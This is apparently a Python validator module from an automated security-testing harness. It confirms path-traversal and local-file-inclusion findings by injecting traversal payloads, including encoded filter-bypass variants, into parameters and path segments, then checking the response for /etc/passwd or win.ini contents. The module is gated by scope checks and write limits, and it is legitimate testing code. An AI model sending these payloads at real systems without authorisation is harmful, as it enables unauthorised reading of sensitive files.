"""
Path-traversal / local-file-inclusion confirmation leg (deterministic, in-band
canonical-file signal).

Detection of this class had a hole the others didn't: there was no `path_traversal`
category at all, so a finding labelled "directory traversal" / "LFI" canonicalised
to nothing and was silently NOT_TESTED (categories.py now defines it). This leg is
the confirmation half: inject a traversal sequence and check the RESPONSE for the
unmistakable contents of a well-known system file -- `/etc/passwd` (`root:...:0:0:`)
on POSIX, `win.ini` (`[extensions]` / `for 16-bit app support`) on Windows.
Matching the actual file contents, not just a 200, is what separates a confirmed
read from a reflected echo.

The injection point can be a query/body parameter OR a path SEGMENT: file servers
commonly expose the name in the URL path itself (`/uploads/<id>` ->
`/uploads/..%2f..%2f..%2fetc%2fpasswd`), so the leg tries the last file-ish path
segment as well as file/path-shaped parameters.

Fires on path_traversal findings, or -- shape-decoupled, like the ssrf/xxe legs --
on any request with a file/path-shaped parameter or a file-ish path segment.
Scope-gated; active (validators.active_enabled), and a non-GET replay additionally
needs validators.allow_mutating_replay (safety gate).
"""
from __future__ import annotations
from harness import scope_lock

import re
from dataclasses import dataclass, field
from typing import Any
from urllib.parse import urlsplit, urlunsplit, parse_qsl

import httpx

from harness import global_throttle, guardrails
from harness.categories import canonicalize
from harness.models import Finding, HttpExchange
from harness.safety_gate import GatedAsyncClient, SafetyGateBlocked, ActionRiskTier
from .routing import LabelRule
from .base import Validator, ValidationResult
from . import effects as fx
from .injection_targets import (param_targets, mutate, replay_headers, select_targets, coverage_note,
                                tested_inputs, NAMED_PARAMETER_UNTESTED)
from .request_inputs import leaf_name

_FILE_PARAM_NAMES = {"file", "filename", "path", "filepath", "page", "template", "doc",
                     "document", "download", "load", "read", "include", "view", "img",
                     "image", "attachment", "name", "dir", "folder", "resource", "item"}
_FILE_VALUE = re.compile(r"(^|/)[\w\-. ]+\.\w{1,5}$|[\\/]")

# Path segments that mark a file-serving route whose traversal lives in the path
# segment itself. Single source of truth -- orchestrator's shape routing imports
# this so the two never drift.
FILEISH_PATH_SEGMENTS = {"uploads", "upload", "files", "file", "download", "downloads",
                         "attachment", "attachments", "static", "docs", "documents",
                         "media", "assets", "images", "img", "export", "reports"}

# Traversal payloads: deep POSIX + Windows, filter-bypass encodings (`....//`
# collapses to `../` after a naive strip; URL-encoded dots and encoded slashes for
# path-segment injection where a raw `../` would be normalised by the client).
_PREFIXES = ("../../../../../../../../", "..\\..\\..\\..\\..\\..\\..\\..\\",
             "....//....//....//....//....//", "%2e%2e%2f" * 8, "..%2f" * 8,
             "%2e%2e/" * 8, "/", "")
_TARGETS = {
    "etc/passwd": re.compile(r"root:.*:0:0:", re.IGNORECASE),
    "windows/win.ini": re.compile(r"\[extensions\]|for 16-bit app support", re.IGNORECASE),
}
_MAX_PARAMS = 6
_PATHSEG = "pathseg"

# Review pt 7: the shape-decoupled fallback (probe any file/path-shaped request
# even when the LLM labelled it something else -- like the ssrf/xxe legs) is
# intentional coverage for unlabelled/mislabelled findings. But it should NOT
# fire for a finding whose class is DEFINITIONALLY a response-header/transport
# concern with no relationship to reading a file off disk: a CSP, CORS or TLS
# finding that merely happens to sit on a file-serving URL is not a
# path-traversal hypothesis, and sending traversal probes off the back of it is
# just unrequested active traffic. Narrow, explicit, and canonical so it never
# suppresses a genuinely file-read-adjacent class (misconfig, info_disclosure,
# recon, anomaly, etc. still get the shape-decoupled probe).
_NOT_FILE_READ_CLASSES = {"csp", "cors", "crypto", "sqli", "idor", "business_logic"}


def _file_shaped(exchange: HttpExchange) -> list[tuple[str, str]]:
    qs = dict(parse_qsl(urlsplit(exchange.url).query, keep_blank_values=True))
    out = []
    for loc, param in param_targets(exchange):
        val = qs.get(param, "") if loc == "query" else ""
        if leaf_name(param).lower() in _FILE_PARAM_NAMES or _FILE_VALUE.search(val or ""):
            out.append((loc, param))
    return out


def _last_segment_index(url: str) -> int | None:
    segs = urlsplit(url).path.split("/")
    for i in range(len(segs) - 1, -1, -1):
        if segs[i]:
            return i
    return None


def _fileish_segment(url: str) -> bool:
    segs = [s for s in urlsplit(url).path.split("/") if s]
    return any(s.lower() in FILEISH_PATH_SEGMENTS for s in segs)


def _mutate_last_segment(url: str, value: str) -> str | None:
    """Replace the last non-empty path segment with `value` verbatim (no
    re-encoding, so `%2e%2e%2f` survives into the path)."""
    parts = urlsplit(url)
    segs = parts.path.split("/")
    idx = None
    for i in range(len(segs) - 1, -1, -1):
        if segs[i]:
            idx = i
            break
    if idx is None:
        return None
    segs[idx] = value
    return urlunsplit((parts.scheme, parts.netloc, "/".join(segs), parts.query, parts.fragment))


@dataclass
class _TraversalRun:
    """One validation's payload plan and shared request parts, and what its probes have seen."""
    finding: Finding
    exchange: HttpExchange
    targets: list[tuple[str, str]]
    coverage: str
    method: str
    session_ref: Any
    request_headers: dict
    plan: list[tuple[str, str, str, str]]
    planned: int
    limited: bool
    tested: Any
    points: str
    baseline: dict[str, set]
    stepped: int = 0
    answered: int = 0
    unsendable: list[str] = field(default_factory=list)
    errors: list[str] = field(default_factory=list)
    refused: str = ""
    held: Any = None      # the guardrail of the refusal that stopped the leg
    ceiling: Any = None   # the write ceiling that holds every probe past the allowance
    baseline_echoes: int = 0


class PathTraversalValidator(Validator):
    name = "path_traversal"
    polling_excluded = True
    # Engagement-path labels this leg confirms (validators/routing.py).
    engagement_labels = LabelRule(phrases=("traversal", "lfi", "file inclusion"))
    finding_classes = {"path_traversal", "path traversal", "directory traversal",
                       "lfi", "local file inclusion", "file inclusion"}
    active = True
    effects = frozenset({fx.READS, fx.WRITES, fx.USES_CREDENTIALS})

    def __init__(self, *, allowed_hosts: list[str] | None = None, timeout: float = 10.0,
                 run_context=None):
        self.allowed_hosts = allowed_hosts or []
        self.timeout = timeout
        self.run_context = run_context

    def applies(self, finding: Finding, exchange: HttpExchange) -> bool:
        # A finding explicitly labelled this class (or a traversal synonym)
        # routes whenever there is any injectable parameter -- unchanged.
        if super().applies(finding, exchange) and bool(param_targets(exchange)):
            return True
        # Shape-decoupled fallback, suppressed for header/transport-only classes
        # that are never a file read (review pt 7).
        if canonicalize(finding.vulnerability_class) in _NOT_FILE_READ_CLASSES:
            return False
        return bool(_file_shaped(exchange)) or _fileish_segment(exchange.url)

    def claims_class(self, finding: Finding, exchange: HttpExchange | None = None) -> bool:
        """applies() also routes by a file-shaped exchange; a confirmation proves
        this validator's class only for a finding of that class."""
        return Validator.applies(self, finding, exchange)

    def _skip(self, why: str, guardrail=None) -> ValidationResult:
        return ValidationResult(self.name, "skipped", "path_traversal", summary=why,
                                guardrail=guardrail.to_dict() if guardrail else None)

    def _targets(self, exchange: HttpExchange, finding: Finding) -> tuple[list[tuple[str, str]], str]:
        params = param_targets(exchange)
        has_segment = _last_segment_index(exchange.url) is not None
        located_on_path = (finding.parameter_location or "").strip().lower() == "path"
        if getattr(finding, "parameter_only", False):
            # Per-parameter dispatch (coverage case drive): exactly one injection
            # point, whatever its shape. On the path location it is the last path
            # segment: the request-level attempt after each parameter was tested
            # on its own. An input the request lacks is not tested at all.
            if located_on_path:
                return ([(_PATHSEG, "")], "") if has_segment else ([], NAMED_PARAMETER_UNTESTED)
            return select_targets(finding, params, _MAX_PARAMS, available=params)
        if has_segment and located_on_path:
            # The path segment is always tried, so a path-located finding is covered.
            finding = finding.model_copy(update={"parameter_name": ""})
        targets, coverage = select_targets(
            finding, _file_shaped(exchange) or params, _MAX_PARAMS, available=params, exchange=exchange)
        if has_segment:
            targets.append((_PATHSEG, ""))
        return targets, coverage

    def _mutated(self, exchange: HttpExchange, loc: str, param: str, value: str) -> tuple[str, str]:
        if loc == _PATHSEG:
            return (_mutate_last_segment(exchange.url, value) or exchange.url), (exchange.request_body or "")
        return mutate(exchange, loc, param, value)

    def _ceiling_spent(self, finding: Finding, method: str) -> bool:
        """Whether the run gate's per-finding mutating ceiling has no send
        left for this leg's finding. Once it is spent, every remaining mutating
        payload is refused too, so the refusal ends the leg rather than marking one
        payload unsendable. Read from the gate's own accounting, never from the
        refusal's wording. Only a mutating send keyed on a finding is counted; an
        accounting the gate cannot answer counts as spent (fail closed: the leg
        stops incomplete instead of reading the refusals as a negative)."""
        finding_id = getattr(finding, "finding_id", "") or ""
        if not finding_id:
            return False
        try:
            gate = self.run_context.gate
            if gate.classify(method) != ActionRiskTier.MUTATING:
                return False
            return gate.mutating_headroom(finding_id, self.name)[0] == 0
        except Exception:  # boundary: fails closed: unknown risk tier counts as mutating
            return True

    def _write_allowance(self, finding: Finding, method: str) -> int | None:
        """How many more mutating sends the run gate allows this leg's finding, or None when its sends are not counted (a safe method, no finding
        id, no run gate, or an accounting the gate cannot answer: then the ceiling
        cut below still ends the leg at the first refusal)."""
        finding_id = getattr(finding, "finding_id", "") or ""
        if not finding_id or self.run_context is None:
            return None
        try:
            gate = self.run_context.gate
            if gate.classify(method) != ActionRiskTier.MUTATING:
                return None
            return gate.mutating_headroom(finding_id, self.name)[0]
        except Exception:  # boundary: fails closed: unknown risk tier, no write sent
            return None

    async def validate(self, finding: Finding, exchange: HttpExchange) -> ValidationResult:
        host = urlsplit(exchange.url).hostname or ""
        if self.allowed_hosts and not scope_lock.host_in_scope(exchange.url, self.allowed_hosts):
            return self._skip(f"host {host!r} out of scope",
                              guardrails.make("scope", reason=f"host {host!r} out of scope"))
        targets, coverage = self._targets(exchange, finding)
        if not targets and coverage == NAMED_PARAMETER_UNTESTED:
            skipped = self._skip(f"the input this dispatch is bound to ({finding.parameter_location}:"
                                 f"{finding.parameter_name}) is not in the request; untested")
            skipped.control_outcome = coverage
            return skipped
        if not targets:
            return self._skip("no file/path-shaped parameter or path segment to inject a traversal into")
        run = self._pt_setup(finding, exchange, targets, coverage)
        if isinstance(run, ValidationResult):
            return run
        for loc, param, prefix, target in run.plan:
            if run.refused:
                break
            if run.limited and self._write_allowance(finding, run.method) == 0:
                break
            run.stepped += 1
            text, stop = await self._pt_send(run, loc, param, prefix + target)
            if stop:
                break
            if text is None:
                continue
            confirmed = self._pt_read(run, loc, param, prefix, target, text)
            if confirmed is not None:
                return confirmed
        return self._pt_verdict(run)

    def _pt_setup(self, finding: Finding, exchange: HttpExchange, targets: list[tuple[str, str]],
                  coverage: str) -> _TraversalRun | ValidationResult:
        """The session, the payload plan (strongest first when the write ceiling cannot cover it)
        and the captured answer's file signatures; a skip when the ceiling is spent."""
        method = (exchange.method or "GET").upper()
        headers = replay_headers(exchange)
        from .transport import bind_session
        session_ref, request_headers = bind_session(self.run_context, headers)
        # Probes that got no response. A payload the scope lock or the
        # session's origin check cannot send (e.g. a backslash path segment) is
        # refused on its own and the rest still run; a refusal that ends the
        # run (budget, cancellation, mutating replay) stops the leg, and so does
        # the per-finding mutating ceiling once it is spent: the gate would
        # refuse every remaining payload alike. A probe that never answered is
        # not part of a negative.
        plan = [(loc, param, prefix, target) for loc, param in targets
                for prefix in _PREFIXES for target in _TARGETS]
        planned = len(plan)
        # r9: a write request with several inputs planned up to 7 x 16 payloads
        # against a per-finding ceiling of 20; 203 legs sent until the gate refused
        # and stopped, most inputs never tried. A leg the ceiling cannot cover sends
        # every input's strongest encodings first, stops while the gate still has
        # the allowance it read (a payload no transport can send costs none of it)
        # and says the check is partial; with nothing left it sends nothing.
        allowance = self._write_allowance(finding, method)
        limited = allowance is not None and allowance < planned
        # The per-finding write ceiling that holds every probe past the allowance.
        ceiling = (guardrails.finding_limit(self.run_context.gate, finding.finding_id, self.name, planned)
                   or guardrails.make("ceiling_reached", check=self.name, required=planned,
                                  reason=f"the write ceiling left room for {allowance} of "
                                         f"{planned} probe(s)")) if limited else None
        if limited:
            if allowance == 0:
                return self._skip("path-traversal replay declined: this finding's mutating-request "
                                  "ceiling (R16) is spent; nothing sent", ceiling)
            rank = {p: i for i, p in enumerate(_PREFIXES)}
            files = {t: i for i, t in enumerate(_TARGETS)}
            plan = sorted(plan, key=lambda step: (rank[step[2]], files[step[3]]))
        # Under a per-parameter dispatch, the one input this leg was bound to.
        tested = tested_inputs(finding, targets)
        points = ", ".join("the path segment" if loc == _PATHSEG else f"{loc} parameter {param!r}"
                           for loc, param in targets)
        # The captured answer is the benign baseline for this endpoint. A
        # file signature it already carries (a default page quoting a passwd line,
        # a viewer that ignores the parameter) is not a read the payload caused, so
        # a probe confirms only with a signature match the baseline lacks.
        baseline = {t: set(m.findall(exchange.response_body or "")) for t, m in _TARGETS.items()}
        return _TraversalRun(finding, exchange, targets, coverage, method, session_ref,
                             request_headers, plan, planned, limited, tested, points, baseline,
                             ceiling=ceiling)

    async def _pt_send(self, run: _TraversalRun, loc: str, param: str,
                       payload: str) -> tuple[str | None, bool]:
        """(answer text, False) when answered; (None, False) to skip this payload (recorded);
        (None, True) when a refusal stops the leg (in `run.refused`)."""
        finding, method = run.finding, run.method
        url, body = self._mutated(run.exchange, loc, param, payload)
        label = f"{'path segment' if loc == _PATHSEG else param} <- {payload}"
        try:
            # Only through the run (Validator's no-run guard).
            from harness.run_context import TypedRequest
            outcome = await self.run_context.executor().execute(
                TypedRequest(method, url, headers=run.request_headers,
                             body=body or None),
                capability=self.name, session_ref=run.session_ref,
                case_ref=finding.finding_id or "", max_redirects=0)
            if not outcome.executed:
                ceiling_cut = (outcome.outcome == "blocked"
                               and self._ceiling_spent(finding, method))
                if outcome.outcome in ("out_of_scope", "blocked") and not ceiling_cut:
                    run.unsendable.append(f"{label}: {outcome.outcome}")
                    if outcome.outcome == "blocked" and run.held is None:   # e.g. writes off
                        run.held = guardrails.Guardrail.from_dict(guardrails.from_outcome(outcome))
                    return None, False
                why = getattr(outcome, "error", "") or ""
                run.refused = (f"path-traversal replay declined: {outcome.outcome}"
                               + (f" ({why})" if why else ""))
                run.held = guardrails.Guardrail.from_dict(guardrails.from_outcome(outcome))
                return None, True
            if not outcome.ok:
                art = getattr(outcome, "artifact", None)
                run.errors.append(f"{label}: "
                                  f"{getattr(art, 'transport_outcome', '') or outcome.error}")
                return None, False
            text = outcome.body or ""
        except SafetyGateBlocked as blocked:
            # One probe URL the gate refuses must not abort the whole leg
            # and be mislabelled a mutating-replay denial. A traversal
            # payload can produce a URL the scope lock cannot validate
            # (e.g. backslash path segments), which fails closed as
            # out-of-scope: skip that payload and try the rest. A genuine
            # mutating-replay denial still terminates -- nothing more can send.
            if blocked.decision.tier == ActionRiskTier.OUT_OF_SCOPE:
                run.unsendable.append(f"{label}: out_of_scope")
                return None, False
            run.refused = (f"path-traversal replay not authorized by the safety gate "
                           f"({blocked.decision.reason})")
            run.held = guardrails.from_authorization(blocked.decision)
            return None, True
        except httpx.HTTPError as e:
            run.errors.append(f"{label}: {e.__class__.__name__}")
            return None, False
        return text, False

    def _pt_read(self, run: _TraversalRun, loc: str, param: str, prefix: str, target: str,
                 text: str) -> ValidationResult | None:
        """Confirmed when the answer carries a file signature the captured baseline lacks."""
        run.answered += 1
        marker = _TARGETS[target]
        found = set(marker.findall(text))
        if found and not found - run.baseline[target]:
            run.baseline_echoes += 1
        elif found:
            where = "path segment" if loc == _PATHSEG else f"{loc} parameter {param!r}"
            return ValidationResult(
                self.name, "confirmed", "path_traversal", confidence=0.95,
                summary=f"Path traversal confirmed: the {where} read an arbitrary file "
                        f"outside the intended directory.",
                evidence=f"Injected `{prefix + target}` into the {where}; the response contained "
                         f"the canonical contents of {target} (matched /{marker.pattern}/).",
                tested_parameters=run.tested, impact_facts={"data_read": True})
        return None

    def _pt_verdict(self, run: _TraversalRun) -> ValidationResult:
        """No file read: skipped, inconclusive (unanswered or partial) or not_confirmed."""
        answered, errors, refused, unsendable = run.answered, run.errors, run.refused, run.unsendable
        planned, tested = run.planned, run.tested
        held, ceiling = run.held, run.ceiling
        if not answered and not errors:
            # Nothing reached the target: a declined leg, as before.
            return self._skip(refused or f"path-traversal replay declined: every payload was "
                                         f"refused ({unsendable[0] if unsendable else 'none sent'})",
                              held)
        if refused or errors:
            unanswered = planned - answered - len(unsendable)
            why = "; ".join(([refused] if refused else []) + errors[:3])
            return ValidationResult(
                self.name, "inconclusive", "path_traversal", confidence=0.0,
                summary=f"Path-traversal check incomplete: {unanswered} of {planned} probe(s) got no "
                        f"response ({why}); not a negative result",
                evidence=f"{answered} answered probe(s) returned no system-file contents, but a "
                         f"probe that never answered cannot show them.", tested_parameters=tested,
                guardrail=(held or ceiling).to_dict() if (held or ceiling) else None)
        skipped = (f" {len(unsendable)} payload(s) could not be sent at all (e.g. {unsendable[0]})."
                   if unsendable else "")
        if run.baseline_echoes:
            skipped += (f" {run.baseline_echoes} response(s) carried only file signatures the captured "
                        f"baseline already shows, which is not a read the payload caused.")
        if run.limited and run.stepped < planned:
            return ValidationResult(
                self.name, "inconclusive", "path_traversal", confidence=0.0,
                summary=f"Path-traversal check partial: this finding's mutating-request ceiling "
                        f"(R16) left room for {run.stepped} of {planned} probe(s); not a negative result",
                evidence=f"{answered} answered probe(s) across {run.points}, the strongest encodings "
                         f"first, returned no system-file contents.{skipped}",
                tested_parameters=tested, guardrail=ceiling.to_dict())
        return ValidationResult(
            self.name, "not_confirmed", "path_traversal", confidence=0.0,
            summary="No system-file contents returned -- traversal appears blocked or not a file read",
            evidence=f"Tried {len(run.targets)} injection point(s) ({run.points}) across {len(_PREFIXES)} traversal "
                     f"encodings; neither /etc/passwd nor win.ini contents appeared.{skipped}"
                     + coverage_note(run.coverage, run.finding, run.exchange),
            control_outcome=run.coverage, tested_parameters=tested,
            guardrail=held.to_dict() if held else None)
